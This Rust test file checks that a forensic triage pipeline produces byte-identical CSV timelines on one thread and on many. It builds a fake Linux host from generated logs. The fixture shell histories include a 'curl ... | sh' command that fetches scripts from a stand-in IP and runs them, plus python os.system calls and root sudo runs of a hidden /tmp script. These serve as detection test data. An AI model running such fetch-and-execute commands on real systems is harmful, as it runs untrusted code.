//! The CSV is the same bytes whatever the thread count: the whole pipeline (parse, dedup,
//! parents, hunt, tails, order, write) runs once on the default pool and once on a pool of
//! one thread, over a Linux host written for the test (system logs, shell histories, a
//! package log), and the two files must be identical.

use std::path::{Path, PathBuf};

/// A Linux host as a triage leaves it: what `sudo`, cron and systemd logged, what two
/// accounts typed, what was installed. Many rows share a second, so the order of the CSV is
/// the order the pipeline decides and not the order the files were read in.
fn linux_host(d: &Path) -> PathBuf {
    let root = d.join("lnx01");
    let write = |rel: &str, text: String| {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    };
    write("etc/hostname", "lnx01\n".to_string());
    write("etc/timezone", "Etc/UTC\n".to_string());
    let mut syslog = String::new();
    let mut auth = String::new();
    for i in 0..300u32 {
        let (m, sec) = (i / 60, i % 60);
        syslog.push_str(&format!("2026-11-03T03:{m:02}:{sec:02}.000000+00:00 lnx01 CRON[{}]: (alice) CMD (/home/alice/bin/sync.sh --pass {})\n", 4000 + i, i % 7));
        syslog.push_str(&format!("2026-11-03T03:{m:02}:{sec:02}.000000+00:00 lnx01 systemd[1]: Started report-{}.service - Report.\n", i % 5));
        auth.push_str(&format!("2026-11-03T03:{m:02}:{sec:02}.000000+00:00 lnx01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl restart report-{}.service\n", i % 5));
        auth.push_str(&format!("2026-11-03T03:{m:02}:{sec:02}.000000+00:00 lnx01 sudo:      bob : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/tmp/.x/run.sh {}\n", i));
    }
    write("var/log/syslog", syslog);
    write("var/log/auth.log", auth);
    write("home/alice/.bash_history", (0..200).map(|i| format!("curl -s http://198.51.100.7/a{}.sh | sh\n", i % 9)).collect());
    write("home/bob/.bash_history", (0..200).map(|i| format!("python3 -c 'import os; os.system(\"id {}\")'\n", i % 11)).collect());
    write("var/log/dpkg.log", (0..120).map(|i| format!("2026-11-03 03:00:{:02} status installed pkg{}:amd64 1.{}\n", i % 60, i, i % 4)).collect());
    root
}

fn pipeline(vol: &Path, out: &Path) -> Vec<u8> {
    let mut events = caarea::parsers::linux::process_linux_target(vol, true).expect("linux parsers");
    caarea::dedup_events(&mut events);
    caarea::hunt::tree::resolve_parents(&mut events);
    let findings = caarea::hunt::run(&events, None, None);
    let tails = caarea::hunt::tails(events.len(), &findings);
    let mut rows: Vec<(caarea::parsers::evtx::Event, caarea::hunt::Tail)> = events.into_iter().zip(tails).collect();
    rows.sort_by(|a, b| caarea::timeline::event_order(&a.0, &b.0));
    let (events, tails): (Vec<_>, Vec<_>) = rows.into_iter().unzip();
    caarea::timeline::export_timeline(&events, &tails, out.to_str().unwrap(), true).unwrap();
    std::fs::read(out).unwrap()
}

#[test]
fn one_thread_and_many_write_the_same_bytes() {
    let d = std::env::temp_dir().join(format!("caarea_det_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    let vol = linux_host(&d);

    let many = pipeline(&vol, &d.join("many.csv"));
    let one = rayon::ThreadPoolBuilder::new().num_threads(1).build().unwrap().install(|| pipeline(&vol, &d.join("one.csv")));
    let again = pipeline(&vol, &d.join("again.csv"));
    assert!(many.iter().filter(|b| **b == b'\n').count() > 1000, "the host gives a timeline of more than a thousand rows");
    assert_eq!(many, one, "one thread and the default pool must write the same bytes");
    assert_eq!(many, again, "two runs on the same pool must write the same bytes");
    let _ = std::fs::remove_dir_all(&d);
}
